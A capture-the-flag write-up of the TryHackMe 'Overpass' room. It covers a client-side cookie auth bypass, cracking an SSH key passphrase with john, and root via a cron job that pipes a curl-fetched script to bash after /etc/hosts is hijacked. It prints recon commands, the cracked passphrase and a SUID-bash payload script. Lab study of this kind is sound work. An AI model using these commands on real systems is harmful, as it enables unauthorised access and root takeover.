# Overpass

| Field | Value |
| --- | --- |
| Platform | TryHackMe |
| Difficulty | Easy |
| Link | https://tryhackme.com/room/overpass |
| Plan phase | 1.3 Easy CTFs II |
| Date | 2026-12-14 |
| Time spent | ~2 h |

## Summary
Client-side authentication bypass on the `/admin` panel exposes an encrypted
SSH private key for user **james**. Cracking the key passphrase gives SSH
access (user flag). Root is obtained by hijacking a root cron job that fetches
a build script from the hostname `overpass.thm`: since `/etc/hosts` is
world-writable, the hostname is pointed to the attacker, who serves a malicious
script that drops a SUID bash.

## Recon
```bash
nmap -sC -sV -oN nmap/initial 10.114.152.233
nmap -p- --min-rate 5000 -oN nmap/allports 10.114.152.233
gobuster dir -u http://10.114.152.233 -w /usr/share/wordlists/dirb/common.txt -x php,html,txt
```
**Open ports & services:**

| Port | Service | Version | Notes |
| --- | --- | --- | --- |
| 22 | SSH | OpenSSH 8.2p1 (Ubuntu) | Final login as james |
| 80 | HTTP | Golang net/http | Title "Overpass" |

Gobuster found: `/admin`, `/aboutus`, `/downloads`, `/img`, `/css`, `/index.html`.

## Enumeration
`/admin` serves a login panel. Viewing the page source reveals three scripts:
`/main.js`, `/login.js`, `/cookie.js`.

Reading `login.js`:
```js
const statusOrCookie = await response.text()
if (statusOrCookie === "Incorrect credentials") {
    loginStatus.textContent = "Incorrect Credentials"
} else {
    // sets document.cookie = "SessionToken=" + statusOrCookie  → shows admin area
}
```
Authentication is handled **client-side**: access to the admin content depends
only on the presence of a `SessionToken` cookie, which the client itself sets.

## Initial Access (Foothold)
**Auth bypass** — in the browser DevTools console, manually set the cookie:
```javascript
document.cookie = "SessionToken=hacker"
```
Reload `/admin` → the administrator area unlocks, revealing CoreSecurity's
**encrypted SSH private key** (for user james) + a note confirming the user.

Crack the key passphrase:
```bash
ssh2john key.rsa > key_hash      # convert the key to john format FIRST
john key_hash --wordlist=/usr/share/wordlists/rockyou.txt
john key_hash --show             # → passphrase: james13
```
SSH in:
```bash
chmod 600 key.rsa
ssh -i key.rsa james@10.114.152.233   # passphrase: james13
cat user.txt
```

## Privilege Escalation
Enumeration (sudo requires james' login password = dead end; SUID binaries all
standard). The key is cron — `todo.txt` hints at an "automated build script":
```bash
cat /etc/crontab
# * * * * * root curl overpass.thm/downloads/src/buildscript.sh | bash
```
Root fetches a script from the **hostname** `overpass.thm` every minute and
runs it as root. Since name resolution uses `/etc/hosts` first, and:
```bash
ls -l /etc/hosts     # -rw-rw-rw-  → world-writable!
```
we can hijack `overpass.thm` to point at the attacker.

**Pitfall:** `/etc/hosts` already contained a conflicting entry
`127.0.0.1 overpass.thm` (first match wins), so simply appending our line was
ignored by the cron. Remove the conflicting line (note: `sed -i` fails because
james can't create temp files in `/etc/`; use redirection instead):
```bash
grep -v '127.0.0.1 overpass.thm' /etc/hosts > /tmp/h && cat /tmp/h > /etc/hosts
echo "10.114.104.91 overpass.thm" >> /etc/hosts   # attacker IP
cat /etc/hosts     # overpass.thm must resolve ONLY to the attacker
```

On the attacker, serve a malicious build script that drops a SUID bash:
```bash
mkdir -p ~/overpass/downloads/src && cd ~/overpass
cat > downloads/src/buildscript.sh << 'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootbash
chmod +s /tmp/rootbash
EOF
sudo python3 -m http.server 80
```
Wait for the cron (confirmed by a GET from the target IP at a minute boundary
in the http.server log). Then on the target:
```bash
ls -l /tmp/rootbash      # -rwsr-sr-x root root
/tmp/rootbash -p         # -p keeps euid=root
id                       # euid=0(root)
cat /root/root.txt
```

## Flags
- [x] user — `~/user.txt`
- [x] root — `/root/root.txt`
- SSH key passphrase: james13 (redacted in public reports)

## Lessons Learned
- New technique or tool: client-side auth bypass via cookie manipulation
  (DevTools); `ssh2john` + john on an encrypted SSH key; cron + writable
  `/etc/hosts` hostname hijacking → root via SUID bash (`cp /bin/bash` +
  `chmod +s` + `-p`).
- Mistake to avoid next time:
  (1) **appending to `/etc/hosts` is not enough** — a pre-existing entry for
  the same host wins (first match); always `cat /etc/hosts` and remove
  conflicts.
  (2) feeding the raw SSH key to john (needs `ssh2john` first).
  (3) `sed -i` fails without write access to the *directory* — use `> file`.
  (4) restarting the attacker's web server kept killing the cron's fetch —
  leave listeners stable.
- Add to Obsidian notes: when a root cron contacts a resource **by name**
  (hostname, bare command, library), ask "who resolves that name and can I
  hijack it?" → `/etc/hosts`/DNS, `$PATH`, `LD_PRELOAD`. Hostname + writable
  `/etc/hosts` = classic root.

## References
- GTFOBins (SUID bash) — https://gtfobins.github.io/gtfobins/bash/
- ssh2john / John the Ripper